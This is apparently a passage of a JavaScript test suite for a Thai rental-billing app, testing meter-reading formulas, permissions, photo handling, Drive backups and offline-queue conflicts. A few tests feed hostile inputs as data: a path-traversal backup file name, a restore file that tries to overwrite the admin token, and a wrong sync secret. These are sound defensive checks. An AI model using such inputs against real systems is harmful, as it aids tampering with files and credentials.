  check('QR tag 29 แต่ AID อื่น = ร้านค้า', bs('billQr.kind', { payload: otherAid }).data.kind, 'QR ร้านค้า');
  check('QR อ่านไม่ได้', [bs('billQr.kind', { payload: 'hello' }).data.kind, bs('billQr.kind', { payload: '' }).data.kind], ['อ่านไม่ได้', 'อ่านไม่ได้']);
  check('QR เลขบัตร (sub-tag 02)', bs('billQr.kind', { payload: tlv('00', '01') + tlv('29', tlv('00', 'A000000677010111') + tlv('02', '1234567890123')) }).data.promptpayType, 'เลขบัตร/ผู้เสียภาษี');

  // ตัวอย่างการคำนวณ
  const pv = bs('billCalc.preview', { kind: 'utility', method: 'คิดตามจริง (บวกส่วนต่างจากราคาขั้นต่ำ)', cfg: { rate: 25, minUnits: 5, minFlat: 150 }, units: 6 });
  check('billCalc.preview ค่าไฟ 175 บาท', [pv.data.satang, /175/.test(pv.data.text)], [17500, true]);
  check('billCalc.preview ค่าปรับขั้นบันได 8 วัน = 250', bs('billCalc.preview', { kind: 'late', method: 'ขั้นบันได', cfg: { tiers: [{ from: 1, to: 5, daily: 20 }, { from: 6, to: 10, daily: 50 }] }, overdue: 5000, days: 8, daysInMonth: 31 }).data.satang, 25000);
  check('billCalc.preview วิธีแปลก → ok:false', bs('billCalc.preview', { kind: 'utility', method: 'xyz', cfg: {}, units: 1 }).ok, false);
  check('billCalc.preview ผู้ดูอย่างเดียวใช้ได้', vs('billCalc.preview', { kind: 'utility', method: 'คิดตามจริง', cfg: { rate: 8.5 }, units: 11 }).data.satang, 9350);
}
onCloudflare_ = _cfHost;
check('คืนค่า onCloudflare_ เดิมแล้ว', onCloudflare_(), false);

console.log('\n── 21. จดมิเตอร์ — สูตร ──');
const P = (type, month, value, rolloverAt) => ({ type, month, value, rolloverAt: rolloverAt || '' });
const U = (pts, m) => billMeterUnits_(pts, m);
check('ปกติ 4512→4630 = 118', U([P('ประจำเดือน','2026-10',4512), P('ประจำเดือน','2026-11',4630)], '2026-11').units, 118);
check('ตั้งต้น 4512 → 4630 = 118', [U([P('ตั้งต้น','2026-11',4512), P('ประจำเดือน','2026-11',4630)], '2026-11').units, U([P('ตั้งต้น','2026-11',4512), P('ประจำเดือน','2026-11',4630)], '2026-11').prevFrom], [118, 'ตั้งต้น']);
check('มิเตอร์วน 9950→30 ที่ 10000 = 80', U([P('ประจำเดือน','2026-10',9950), P('ประจำเดือน','2026-11',30,10000)], '2026-11').units, 80);
check('เปลี่ยนมิเตอร์ 4512→ถอด 4600→ใหม่ 0→25 = 113', U([P('ประจำเดือน','2026-10',4512), P('ถอดมิเตอร์เก่า','2026-11',4600), P('มิเตอร์ใหม่','2026-11',0), P('ประจำเดือน','2026-11',25)], '2026-11').units, 113);
const gap = U([P('ประจำเดือน','2026-09',4400), P('ประจำเดือน','2026-11',4630)], '2026-11');
check('เลขก่อนจาก M−2 → รวม 2 เดือน', [gap.units, gap.months], [230, 2]);
check('ไม่มีเลขก่อน → ยังคิดไม่ได้', [U([P('ประจำเดือน','2026-11',4630)], '2026-11').units, U([P('ประจำเดือน','2026-11',4630)], '2026-11').text], [null, 'ใส่เลขตั้งต้นก่อน']);
check('ถอยหลัง → negative', U([P('ประจำเดือน','2026-10',4630), P('ประจำเดือน','2026-11',4512)], '2026-11').negative, true);
check('ข้ามปี: 2026-12 + 1 = 2027-01 · diff 2026-11→2027-02 = 3', [billMonthAdd_('2026-12', 1), billMonthAdd_('2027-01', -1), billMonthDiff_('2026-11', '2027-02')], ['2027-01', '2026-12', 3]);
const W = (info, ctx) => billMeterRoomWarnings_(info, Object.assign({ occupied: true, history: [], spikePct: 50, spikeMin: 30, vacantMax: 5, startDiff: null }, ctx)).map(w => w.code);
check('พุ่ง: เฉลี่ย 100 ใช้ 151 → spike', W({ units: 151, months: 1 }, { history: [100, 100, 100] }), ['spike']);
check('ไม่พุ่ง: เฉลี่ย 100 ใช้ 150 (ไม่เกิน 50%)', W({ units: 150, months: 1 }, { history: [100, 100, 100] }), []);
check('ไม่พุ่ง: เฉลี่ย 10 ใช้ 39 (ต่างไม่ถึง 30 หน่วย)', W({ units: 39, months: 1 }, { history: [10, 10, 10] }), []);
check('ห้องมีคน 0 หน่วย → zero', W({ units: 0, months: 1 }, {}), ['zero']);
check('ห้องว่าง 6 หน่วย → vacant · 5 หน่วยไม่เตือน', [W({ units: 6, months: 1 }, { occupied: false }), W({ units: 5, months: 1 }, { occupied: false })], [['vacant'], []]);
check('รวม 2 เดือน → gap', W({ units: 230, months: 2 }, {}), ['gap']);
check('ตั้งต้นต่างจากเลขเดือนก่อน 12 → start-diff', W({ units: 118, months: 1 }, { startDiff: 12 }), ['start-diff']);
check('BillMeters เป็นตาราง Cloudflare อย่างเดียว', [BILL_SHEETS.indexOf('BillMeters') >= 0, syncable_('BillMeters')], [true, false]);
check('ค่าเริ่มเกณฑ์เตือน 50/30/5', ['bill_meter_spike_pct','bill_meter_spike_min','bill_meter_vacant_max'].map(k => String(getSetting_(k, ''))), ['50','30','5']);
check('วิธีคิดที่ใช้หน่วย', [billMethodUsesUnits_('คิดตามจริง'), billMethodUsesUnits_('เหมาจ่ายรายเดือน'), billMethodUsesUnits_('ไม่เก็บ')], [true, false, false]);

console.log('\n── 22. จดมิเตอร์ — บันทึกและสิทธิ์ ──');
onCloudflare_ = () => true;
{
  const bs = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const vs = (action, p) => api(action, Object.assign({ _key: getSetting_('view_token', '') }, p || {}));
  const setStatus = (room, status) => { const r = readRows_(SHEETS.ROOMS).filter(x => x.room === room)[0]; if (r) updateRow_(SHEETS.ROOMS, r._row, Object.assign({}, r, { status })); else api('room.save', { _key: adminKey, record: { room, floor: 1, status, rent: 3000 } }); };
  ['111', '112', '113'].forEach(r => setStatus(r, 'มีผู้เช่า'));
  setStatus('114', 'ว่าง');
  bs('billRoom.save', { rooms: ['111', '112', '113', '114'], patch: { elecMethod: 'คิดตามจริง', elecRate: 6.5 } });
  const ms = (entries) => bs('billMeter.save', { entries: entries.map(e => Object.assign({ kind: 'ไฟ', month: '2026-11', type: 'ประจำเดือน', base: '' }, e)) });
  const row = (room, m, kind) => bs('billMeter.get', { kind: kind || 'ไฟ', month: m || '2026-11' }).data.rooms.filter(r => r.room === room)[0];
  const png = (n) => 'data:image/png;base64,' + Buffer.from('meter-photo-' + n).toString('base64');

  ['bill_meter_spike_pct', 'bill_meter_spike_min', 'bill_meter_vacant_max'].forEach(k => {
    check('เกณฑ์เตือน ' + k + ': ติดลบ/ตัวอักษร/ว่าง → ปฏิเสธ · 0 และเลขปกติรับได้',
      ['-3', 'abc', ''].map(v => bs('billBuilding.save', { values: { [k]: v } }).ok).concat(['0', '60'].map(v => bs('billBuilding.save', { values: { [k]: v } }).ok)), [false, false, false, true, true]);
  });
  bs('billBuilding.save', { values: { bill_meter_spike_pct: '50', bill_meter_spike_min: '30', bill_meter_vacant_max: '5' } });
  check('คืนเกณฑ์เตือน 50/30/5', ['bill_meter_spike_pct', 'bill_meter_spike_min', 'bill_meter_vacant_max'].map(k => String(getSetting_(k, ''))), ['50', '30', '5']);

  check('ไม่มีเลขก่อน → ใส่เลขตั้งต้น', row('111').units, null);
  check('ตั้งต้น + เลขเดือนนี้ บันทึกพร้อมกัน', ms([{ room: '111', type: 'ตั้งต้น', value: 4512 }, { room: '111', value: '4,630' }]).data.results[0].ok, true);
  check('หน่วย 118 ค่าไฟ 767.00', [row('111').units, row('111').charge.satang], [118, 76700]);
  check('ส่งซ้ำด้วย base เก่า เลขเดิม → ok ไม่ซ้ำแถว', [ms([{ room: '111', value: 4630 }]).data.results[0].ok, readRows_(SHEETS.BILL_METERS).filter(r => r.room === '111' && r.type === 'ประจำเดือน').length], [true, 1]);
  check('ส่งเลขอื่นด้วย base เก่า → conflict', !!ms([{ room: '111', value: 4700 }]).data.results[0].conflict, true);
  check('แก้เลขไม่มีเหตุผล → ปฏิเสธ', ms([{ room: '111', value: 4640, base: row('111').updatedAt }]).data.results[0].ok, false);
  check('แก้เลขมีเหตุผล → เก็บประวัติ', (ms([{ room: '111', value: 4640, base: row('111').updatedAt, reason: 'พิมพ์ผิด' }]), [row('111').cur, row('111').history.length, row('111').history[0].reason]), [4640, 1, 'พิมพ์ผิด']);
  check('เลขถอยหลัง → error บอกทางเลือก', /มิเตอร์วน/.test(ms([{ room: '112', type: 'ตั้งต้น', value: 9950 }, { room: '112', value: 30 }]).data.results[0].error), true);
  check('ล้มทั้งห้อง ตั้งต้นไม่ถูกเก็บ', readRows_(SHEETS.BILL_METERS).filter(r => r.room === '112').length, 0);
  check('มิเตอร์วนที่ 10000 → 80 หน่วย', (ms([{ room: '112', type: 'ตั้งต้น', value: 9950 }, { room: '112', value: 30, rolloverAt: 10000 }]), row('112').units), 80);
  // มิเตอร์วนต้องเป็นรอบวนจริง: เลขเดือนนี้ < เลขก่อน และเลขที่วนกลับ > เลขก่อน
  const rb = (room, m) => readRows_(SHEETS.BILL_METERS).filter(r => r.room === room && r.month === m).length;
  const r1 = ms([{ room: '111', month: '2027-02', type: 'ตั้งต้น', value: 4512, reason: 'ตั้งใหม่' }, { room: '111', month: '2027-02', value: 4630, rolloverAt: 10000 }]).data.results[0];
  check('วนกลับบนเลขปกติ (4512→4630 วนที่ 10000) → ปฏิเสธ มี "ห้อง 111:" และไม่เขียนอะไร', [r1.ok, /^ห้อง 111: /.test(r1.error), rb('111', '2027-02')], [false, true, 0]);
  check('วนกลับน้อยกว่าเลขก่อน (9950→30 วนที่ 9000) → ปฏิเสธ', ms([{ room: '112', month: '2027-02', type: 'ตั้งต้น', value: 9950, reason: 'ตั้งใหม่' }, { room: '112', month: '2027-02', value: 30, rolloverAt: 9000 }]).data.results[0].ok, false);
  check('วนกลับแต่ไม่มีเลขเดือนนี้ (รูปอย่างเดียว) → ปฏิเสธ', ms([{ room: '112', month: '2027-02', type: 'ตั้งต้น', value: 9950, reason: 'ตั้งใหม่' }, { room: '112', month: '2027-02', value: '', rolloverAt: 10000, photo: bs('billFile.save', { dataUrl: png('roll') }).data.id }]).data.results[0].ok, false);
  check('ปฏิเสธแล้วไม่มีแถวค้าง (112 รอบ 2027-02)', rb('112', '2027-02'), 0);
  check('เปลี่ยนเฉพาะเลขวนกลับ (10000 → 100000) ไม่ใส่เหตุผล → ปฏิเสธ · ข้อมูลเดิมไม่เปลี่ยน',
    [ms([{ room: '112', value: 30, rolloverAt: 100000, base: row('112').updatedAt }]).data.results[0].ok, row('112').rolloverAt, row('112').history.length], [false, 10000, 0]);
  check('เปลี่ยนเฉพาะเลขวนกลับ มีเหตุผล → บันทึก + ประวัติ',
    [ms([{ room: '112', value: 30, rolloverAt: 100000, reason: 'มิเตอร์ 5 หลัก', base: row('112').updatedAt }]).data.results[0].ok, row('112').rolloverAt, row('112').history.length, row('112').history[0].reason.indexOf('มิเตอร์ 5 หลัก') === 0], [true, 100000, 1, true]);
  check('แก้เลขวนเป็น 9990 แต่ยังส่งเลขวนกลับ 10000 มาด้วย (หน้าเก่า) → ปฏิเสธ ไม่บวก 10,000 หน่วย',
    [ms([{ room: '112', value: 9990, rolloverAt: 10000, reason: 'อ่านใหม่', base: row('112').updatedAt }]).data.results[0].ok, row('112').cur], [false, 30]);
  check('แก้เลขวนเป็น 9990 ไม่ส่งเลขวนกลับ → บันทึก หน่วย 40 (ปกติ)',
    [ms([{ room: '112', value: 9990, rolloverAt: '', reason: 'อ่านใหม่', base: row('112').updatedAt }]).data.results[0].ok, row('112').units, row('112').rolloverAt], [true, 40, null]);
  check('ทศนิยม/ติดลบ/ตัวอักษร → ปฏิเสธพร้อมห้อง', ['4630.7', '-5', 'abc'].map(v => /^ห้อง 113: /.test(ms([{ room: '113', type: 'ตั้งต้น', value: v }]).data.results[0].error)), [true, true, true]);
  check('เลขไทย/ช่องว่างรับได้', (ms([{ room: '113', type: 'ตั้งต้น', value: ' ๔๕๑๒ ' }]), row('113').prev), 4512);
  // แก้รอบก่อนจนรอบถัดไปติดลบ → ปฏิเสธ
  ms([{ room: '111', month: '2026-12', value: 4700 }]);
  check('ธ.ค. 4700 ใช้เลข พ.ย. 4640 = 60 หน่วย', row('111', '2026-12').units, 60);
  check('แก้ พ.ย. เป็น 4800 ทำให้ ธ.ค. ติดลบ → ปฏิเสธ', /ติดลบ/.test(ms([{ room: '111', value: 4800, base: row('111').updatedAt, reason: 'x' }]).data.results[0].error), true);
  check('ปฏิเสธแล้วเลขเดิมยังอยู่', row('111').cur, 4640);
  check('ผลการลบบอกรอบถัดไป', /ธ\.ค\. 2569/.test(bs('billMeter.effect', { id: row('111').id }).data.text), true);
  check('ไม่มีรอบถัดไป → บอกว่าไม่มีผล', bs('billMeter.effect', { id: row('111', '2026-12').id }).data.text, 'ไม่มีรอบถัดไปที่ได้รับผล');
  check('ลบต้องมีเหตุผล', bs('billMeter.delete', { id: row('111').id }).ok, false);
  check('ผู้ดู: ดูได้ บันทึกไม่ได้', [vs('billMeter.get', { month: '2026-11' }).ok, vs('billMeter.save', { entries: [] }).ok, vs('billMeter.get', { month: '2026-11' }).data.canEdit], [true, false, false]);
  check('ผู้ดู: ลบไม่ได้', vs('billMeter.delete', { id: row('111').id, reason: 'x' }).ok, false);
  check('ผู้ดูแล: canEdit', bs('billMeter.get', { month: '2026-11' }).data.canEdit, true);
  check('ห้องที่ไม่มีใน Rooms ไม่แสดง ไม่พัง', (insertRow_(SHEETS.BILL_METERS, { id: 'MTRx', room: '999', kind: 'ไฟ', month: '2026-11', type: 'ประจำเดือน', value: 1 }), bs('billMeter.get', { month: '2026-11' }).data.rooms.some(r => r.room === '999')), false);
  readRows_(SHEETS.BILL_UTILITIES).filter(u => u.month === '2026-11' && u.kind === 'ไฟ').forEach(u => bs('billUtility.delete', { id: u.id }));   // ล้างบิลที่หัวข้อ 20 ทิ้งไว้
  check('รวมเกินบิลการไฟฟ้า → overBill', (bs('billUtility.save', { record: { month: '2026-11', kind: 'ไฟ', total: 100, units: 50 } }), bs('billMeter.get', { month: '2026-11' }).data.summary.overBill), true);
  check('ห้องว่าง: มีหน่วย ไม่มีค่าไฟ', (ms([{ room: '114', type: 'ตั้งต้น', value: 10 }, { room: '114', value: 20 }]), [row('114').units, row('114').charge, row('114').occupied]), [10, null, false]);
  check('ตั้งต้นใหม่ทับเลขเดือนก่อนต้องมีเหตุผล', ms([{ room: '111', month: '2027-01', type: 'ตั้งต้น', value: 4712 }]).data.results[0].ok, false);
  check('ตั้งต้นใหม่มีเหตุผล → เตือนส่วนต่าง', (ms([{ room: '111', month: '2027-01', type: 'ตั้งต้น', value: 4712, reason: 'ลอกจาก Horga' }]), row('111', '2027-01').warnings.some(w => w.code === 'start-diff')), true);

  // ค่าไฟเหมา
  setStatus('115', 'มีผู้เช่า');
  bs('billRoom.save', { rooms: ['115'], patch: { elecMethod: 'เหมาจ่ายรายเดือน', elecRate: 900 } });
  check('เหมาจ่าย ยังไม่มีเลข → ยอดเหมา + ป้าย', [row('115').charge.satang, row('115').chargeLabel, row('115').units], [90000, 'เหมา', null]);
  bs('billRoom.save', { rooms: ['115'], patch: { elecMethod: 'ไม่เก็บ' } });
  check('ไม่เก็บ → 0 + ป้าย', [row('115').charge.satang, row('115').chargeLabel], [0, 'ไม่เก็บ']);

  // คู่เปลี่ยนมิเตอร์
  check('ถอดเก่าโดยไม่มีมิเตอร์ใหม่ → ปฏิเสธ', ms([{ room: '113', type: 'ถอดมิเตอร์เก่า', value: 4600 }]).data.results[0].ok, false);
  check('มิเตอร์ใหม่โดยไม่มีถอดเก่า → ปฏิเสธ', ms([{ room: '113', type: 'มิเตอร์ใหม่', value: 0 }]).data.results[0].ok, false);
  check('ส่งคู่ครบ → ok · 113 หน่วย', (ms([{ room: '113', type: 'ถอดมิเตอร์เก่า', value: 4600 }, { room: '113', type: 'มิเตอร์ใหม่', value: 0 }, { room: '113', value: 25 }]).data.results[0].ok, row('113').units), 113);
  check('แถวเปลี่ยนมิเตอร์โผล่ใน change', (c => [c.oldEnd, c.newStart])(row('113').change), [4600, 0]);
  check('ลบจุดถอดเก่า → ลบทั้งคู่', (bs('billMeter.delete', { id: row('113').change.oldId, reason: 'ลงผิด' }), readRows_(SHEETS.BILL_METERS).filter(r => r.room === '113' && (r.type === 'ถอดมิเตอร์เก่า' || r.type === 'มิเตอร์ใหม่')).length), 0);

  // รูป
  const A = bs('billFile.save', { dataUrl: png('a') }).data.id, B = bs('billFile.save', { dataUrl: png('b') }).data.id;
  check('แนบรูปแรก', (ms([{ room: '114', value: 20, photo: A, base: row('114').updatedAt }]), row('114').photo), A);
  check('เปลี่ยนรูป → รูปเก่าถูกลบ', (ms([{ room: '114', value: 20, photo: B, base: row('114').updatedAt }]), [billBlobGet_(A), billBlobGet_(B) !== null, row('114').photo]), [null, true, B]);
  const C = bs('billFile.save', { dataUrl: png('c') }).data.id;
  check('ถ่ายรูปอย่างเดียว → ok', ms([{ room: '112', month: '2026-12', value: '', photo: C }]).data.results[0].ok, true);
  check('photoOnly = 1 และยังไม่มีหน่วย', (r => [r.summary.photoOnly, r.rooms.filter(x => x.room === '112')[0].units])(bs('billMeter.get', { month: '2026-12' }).data), [1, null]);
  check('ไม่มีรูป ไม่มีเลข → ปฏิเสธ', ms([{ room: '113', month: '2026-12', value: '' }]).data.results[0].ok, false);
  check('ลบจุด → รูปถูกลบ', (bs('billMeter.delete', { id: row('112', '2026-12').id, reason: 'ถ่ายผิดห้อง' }), billBlobGet_(C)), null);

  // ลบเลขรอบก่อน ต้องไม่ทำให้รอบถัดไปที่ "วนกลับเป็น 0" ผิด
  const rid = (room, m, t) => readRows_(SHEETS.BILL_METERS).filter(r => r.room === room && r.kind === 'น้ำ' && r.month === m && r.type === (t || 'ประจำเดือน'))[0].id;
  ms([{ room: '114', kind: 'น้ำ', month: '2028-03', type: 'ตั้งต้น', value: 20 }, { room: '114', kind: 'น้ำ', month: '2028-03', value: 9950 }, { room: '114', kind: 'น้ำ', month: '2028-04', value: 30, rolloverAt: 10000 }]);
  const eff = bs('billMeter.effect', { id: rid('114', '2028-03') }).data;
  check('ลบรอบก่อนที่ทำให้รอบวนผิด → effect บอก blocked + ห้อง/เดือน', [eff.blocked, /ห้อง 114/.test(eff.text), /เม\.ย\. 2571/.test(eff.text)], [true, true, true]);
  const dl = bs('billMeter.delete', { id: rid('114', '2028-03'), reason: 'ทดสอบ' });
  check('ลบรอบก่อนที่ทำให้รอบวนผิด → ปฏิเสธ + ข้อมูลไม่หาย', [dl.ok, /ห้อง 114/.test(dl.error || ''), readRows_(SHEETS.BILL_METERS).filter(r => r.room === '114' && r.kind === 'น้ำ' && r.month === '2028-03').length], [false, true, 2]);
  check('ลบรอบที่ใส่เลขวนเอง (2028-04) ได้', bs('billMeter.delete', { id: rid('114', '2028-04'), reason: 'ทดสอบ' }).ok, true);
  check('ลบ 2028-03 ได้เมื่อไม่มีรอบวนตามหลัง', bs('billMeter.delete', { id: rid('114', '2028-03'), reason: 'ทดสอบ' }).ok, true);
  // ลบแล้วรอบวนยังถูกต้อง → อนุญาต
  ms([{ room: '114', kind: 'น้ำ', month: '2028-05', type: 'ตั้งต้น', value: 9900 }, { room: '114', kind: 'น้ำ', month: '2028-05', value: 9950 }, { room: '114', kind: 'น้ำ', month: '2028-06', value: 30, rolloverAt: 10000 }]);
  check('ลบรอบก่อนแล้วรอบวนยังถูกต้อง → effect ไม่ blocked', !bs('billMeter.effect', { id: rid('114', '2028-05') }).data.blocked, true);
  check('ลบรอบก่อนแล้วรอบวนยังถูกต้อง → ลบได้ หน่วยรอบวน 130', (bs('billMeter.delete', { id: rid('114', '2028-05'), reason: 'ทดสอบ' }).ok, bs('billMeter.get', { kind: 'น้ำ', month: '2028-06' }).data.rooms.filter(r => r.room === '114')[0].units), 130);
  ['2028-06', '2028-05'].forEach(m => readRows_(SHEETS.BILL_METERS).filter(r => r.room === '114' && r.kind === 'น้ำ' && r.month === m).forEach(r => bs('billMeter.delete', { id: r.id, reason: 'ล้าง' })));

  // สรุปรอบ
  const sm = bs('billMeter.get', { month: '2026-11' }).data;
  check('สรุป: ห้องที่ยังไม่จดอยู่ใน missing', [sm.summary.total === sm.rooms.length, sm.summary.missing.indexOf('115') >= 0, sm.summary.missing.indexOf('111') < 0], [true, true, true]);
  check('ห้องเรียงตามชั้น แล้วห้อง', sm.rooms.map(r => r.room).slice(0, 3), ['111', '112', '113']);

  // น้ำ
  bs('billRoom.save', { rooms: ['111'], patch: { waterMethod: 'คิดตามจริง', waterRate: 20 } });
  const w0 = bs('billWater.check', { month: '2026-11' }).data;
  check('น้ำคิดตามหน่วยแต่ยังไม่มีเลข → missingRooms', w0.missingRooms.indexOf('111') >= 0, true);
  check('waterNeeded', bs('billMeter.get', { kind: 'น้ำ', month: '2026-11' }).data.waterNeeded, true);
  ms([{ room: '111', kind: 'น้ำ', type: 'ตั้งต้น', value: 100 }, { room: '111', kind: 'น้ำ', value: 110 }]);
  const w1 = bs('billWater.check', { month: '2026-11' }).data;
  check('น้ำมีเลขแล้ว → นับยอด 200 บาท ไม่อยู่ใน missing', [w1.expectedSatang - w0.expectedSatang, w1.missingRooms.indexOf('111') < 0], [20000, true]);

  onCloudflare_ = () => false;
  check('Apps Script จริง: billMeter.save ถูกปฏิเสธ', bs('billMeter.save', { entries: [] }).ok, false);
  onCloudflare_ = () => true;
}
onCloudflare_ = _cfHost;

console.log('\n── สำรองข้อมูลบิลลง Drive (ฝั่ง Apps Script เขียนไฟล์) ──');
onCloudflare_ = () => true;
{
  const mock = require('./mock-gas.js').store;
  const filesIn = n => (mock.folders.get(n) || []);
  setSetting_('backup_keep', '30');
  const dump = billBackupDump_();
  check('ไฟล์สำรองบิล: ชนิด bill และมีครบทุกตาราง BILL_SHEETS', dump.kind === 'bill' && BILL_SHEETS.filter(n => n !== SHEETS.TENANT_DOCS).every(n => Array.isArray(dump.sheets[n])), true);
  check('ไฟล์สำรองบิล: ไม่มีตารางอื่น (ไม่มี Users/Sessions/Settings ใน sheets)', Object.keys(dump.sheets).every(n => BILL_SHEETS.indexOf(n) >= 0), true);
  check('ไฟล์สำรองบิล: ค่าตั้งบิลมี bill_name', dump.billSettings.some(r => r.key === 'bill_name'), true);
  check('ไฟล์สำรองบิล: ไม่มีแถวลับ (admin_token ฯลฯ)', dump.billSettings.every(r => SECRET_SETTINGS.indexOf(r.key) < 0) && JSON.stringify(dump).indexOf(getSetting_('admin_token', 'x')) < 0, true);
  check('ไฟล์สำรองบิล: ค่าตั้งเฉพาะ bill_/fan_rooms/tenancy_expiry_warn_days', dump.billSettings.every(r => /^bill_/.test(r.key) || r.key === 'fan_rooms' || r.key === 'tenancy_expiry_warn_days'), true);

  // ไฟล์ข้อมูล
  const jr = billBackupReceive_({ kind: 'json', name: 'bill-2026-12-02-0200.json', content: JSON.stringify(dump), counts: dump.counts });
  check('เขียนไฟล์ข้อมูลบิลลง Drive สำเร็จ', jr.ok && jr.name === 'bill-2026-12-02-0200.json', true);
  check('ไฟล์ข้อมูลอยู่ในโฟลเดอร์ "บิล"', filesIn('บิล').map(f => f.getName()), ['bill-2026-12-02-0200.json']);
  check('ชื่อไฟล์ผิดรูปถูกปฏิเสธ', billBackupReceive_({ kind: 'json', name: '../x.json', content: '{}' }).ok, false);
  check('ชนิดคำขอแปลกถูกปฏิเสธ', billBackupReceive_({ kind: 'zzz' }).ok, false);
  setSetting_('backup_keep', '2');
  billBackupReceive_({ kind: 'json', name: 'bill-2026-12-03-0200.json', content: '{"a":1}' });
  billBackupReceive_({ kind: 'json', name: 'bill-2026-12-04-0200.json', content: '{"a":1}' });
  check('เก็บย้อนหลังตาม backup_keep (2 ชุด)', filesIn('บิล').length, 2);
  setSetting_('backup_keep', '30');

  // รูป
  const png = Buffer.from('PNGDATA-1').toString('base64'), jpg = Buffer.from('JPGDATA-2').toString('base64');
  const ir = billBackupReceive_({ kind: 'images', images: [{ id: 'IMG-AAA', mime: 'image/png', data: png }, { id: 'IMG-BBB', mime: 'image/jpeg', data: jpg }] });
  check('เขียนรูป 2 รูปสำเร็จ', [ir.ok, ir.done, ir.created, ir.existed, ir.failed.length], [true, ['IMG-AAA', 'IMG-BBB'], 2, 0, 0]);
  check('ไฟล์รูปชื่อ <รหัส>.<นามสกุล> ในโฟลเดอร์ "รูป"', filesIn('รูป').map(f => f.getName()).sort(), ['IMG-AAA.png', 'IMG-BBB.jpg']);
  check('เนื้อไฟล์รูปเป็นไบต์จริง ไม่ใช่ข้อความ base64', Buffer.from(filesIn('รูป')[0]._blob.b).toString('utf8'), 'PNGDATA-1');
  const ir2 = billBackupReceive_({ kind: 'images', images: [{ id: 'IMG-AAA', mime: 'image/png', data: png }, { id: 'IMG-CCC', mime: 'image/webp', data: png }] });
  check('ส่งซ้ำ: ชื่อเดิมข้าม ไม่สร้างไฟล์ซ้ำ', [ir2.done, ir2.created, ir2.existed, filesIn('รูป').length], [['IMG-AAA', 'IMG-CCC'], 1, 1, 3]);
  const ir3 = billBackupReceive_({ kind: 'images', images: [{ id: 'IMG-EMPTY', mime: 'image/png', data: '' }, { id: 'IMG-DDD', mime: 'image/png', data: png }] });
  check('รูปเสียรูปเดียวไม่ขวางรูปอื่น', [ir3.ok, ir3.done, ir3.failed.map(f => f.id)], [true, ['IMG-DDD'], ['IMG-EMPTY']]);
  check('รหัสรูปแปลก ๆ ถูกทำให้เป็นชื่อไฟล์ปลอดภัย', billImageName_('a/b c', 'image/jpeg'), 'a_b_c.jpg');

  // ผ่านประตู doPost / syncHandle_
  const secret = props_().getProperty(SYNC_PROP.SECRET) || 'S3CRET';
  props_().setProperty(SYNC_PROP.SECRET, secret);
  check('billBackup ด้วยรหัสลับผิด → ปฏิเสธ', syncHandle_({ op: 'billBackup', secret: 'x', kind: 'images', images: [] }).ok, false);
  check('billBackup ด้วยรหัสลับถูก → รับ', syncHandle_({ op: 'billBackup', secret: secret, kind: 'images', images: [] }).ok, true);

  // กู้คืนผ่านปุ่มกู้คืนเดิม
  setSetting_('bill_name', 'ชื่อเดิม');
  setSetting_('backup_keep', '17');
  const st1 = importAll_({ data: { sheets: {}, billSettings: [{ key: 'bill_name', value: 'ชื่อจากไฟล์' }, { key: 'bill_late_cap', value: '77' }, { key: 'admin_token', value: 'EVIL' }, { key: 'backup_keep', value: '1' }] }, mode: 'merge' });
  check('กู้ค่าตั้งบิลแบบเพิ่ม: ไม่ทับค่าที่มีอยู่', getSetting_('bill_name', ''), 'ชื่อเดิม');
  check('กู้ค่าตั้งบิลแบบเพิ่ม: ไม่แตะแถวลับ/ค่าที่ไม่ใช่ของบิล', [getSetting_('admin_token', '') !== 'EVIL', getSetting_('backup_keep', '')], [true, '17']);
  importAll_({ data: { sheets: {}, billSettings: [{ key: 'bill_name', value: 'ชื่อจากไฟล์' }] }, mode: 'replace' });
  check('กู้ค่าตั้งบิลแบบแทนที่: ทับเฉพาะค่าตั้งบิล ค่าอื่นอยู่ครบ', [getSetting_('bill_name', ''), getSetting_('backup_keep', '')], ['ชื่อจากไฟล์', '17']);
  setSetting_('backup_keep', '30');
  const bigDump = JSON.parse(JSON.stringify(dump));
  let imp; try { imp = importAll_({ data: bigDump, mode: 'merge' }); } catch (e) { imp = String(e); }
  check('importAll_ รับไฟล์สำรองบิลได้ (ตารางบิล)', typeof imp === 'object' && BILL_SHEETS.filter(n => n !== SHEETS.TENANT_DOCS).every(n => n in imp), true);
}
onCloudflare_ = _cfHost;

console.log('\n── B3 คิวค้างส่งเก่าห้ามทับเลขที่บันทึกใหม่กว่า ──');
onCloudflare_ = () => true;
{
  const bs = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const tick = () => { const t0 = Date.now(); while (Date.now() - t0 < 5); };      // เวลาบันทึกเป็นมิลลิวินาที — ให้แต่ละครั้งห่างกัน
  const ms = (entries) => (tick(), bs('billMeter.save', { entries: entries.map(e => Object.assign({ kind: 'ไฟ', month: '2029-01', type: 'ประจำเดือน', base: '' }, e)) }).data.results[0]);
  const row = (room) => bs('billMeter.get', { kind: 'ไฟ', month: '2029-01' }).data.rooms.filter(r => r.room === room)[0];
  const png = (n) => 'data:image/png;base64,' + Buffer.from('b3-photo-' + n).toString('base64');
  ['116', '117'].forEach(r => api('room.save', { _key: adminKey, record: { room: r, floor: 1, status: 'มีผู้เช่า', rent: 3000 } }));
  ms([{ room: '116', type: 'ตั้งต้น', value: 100 }, { room: '116', value: 150 }]);
  const base0 = row('116').updatedAt;                      // หน้าจอโหลดตอนนี้ → คิวจะจำ base นี้
  const live = ms([{ room: '116', value: 160, base: base0, reason: 'จดสดครั้งที่สอง' }]);        // บันทึกสดสำเร็จ (เวลาใหม่กว่า)
  check('บันทึกสดสำเร็จ → เลข 160', [live.ok, row('116').cur], [true, 160]);
  const stale = ms([{ room: '116', value: 155, base: base0, reason: 'จากคิวเก่า' }]);           // คิวเก่าส่งทีหลังด้วย base เดิม
  check('คิวเก่า (base เดิม) ส่งทีหลังเลขต่างกัน → ไม่ทับ ได้ conflict พร้อมเลขในระบบ', [stale.ok, stale.conflict && stale.conflict.value, row('116').cur], [false, 160, 160]);
  check('conflict บอกเวลาบันทึกล่าสุดที่ตรงกับแถวจริง', stale.conflict.updatedAt, row('116').updatedAt);
  check('ไม่มีประวัติเพิ่มจากคิวเก่า (ประวัติ 1 รายการ)', row('116').history.length, 1);
  const Pn = bs('billFile.save', { dataUrl: png('new') }).data.id;
  const stale2 = ms([{ room: '116', value: 155, photo: Pn, base: base0, reason: 'x' }]);
  check('คิวเก่าที่มีรูปใหม่ → ไม่ทับ แถวไม่มีรูปของคิวเก่า', [stale2.ok, !!stale2.conflict, row('116').photo || ''], [false, true, '']);
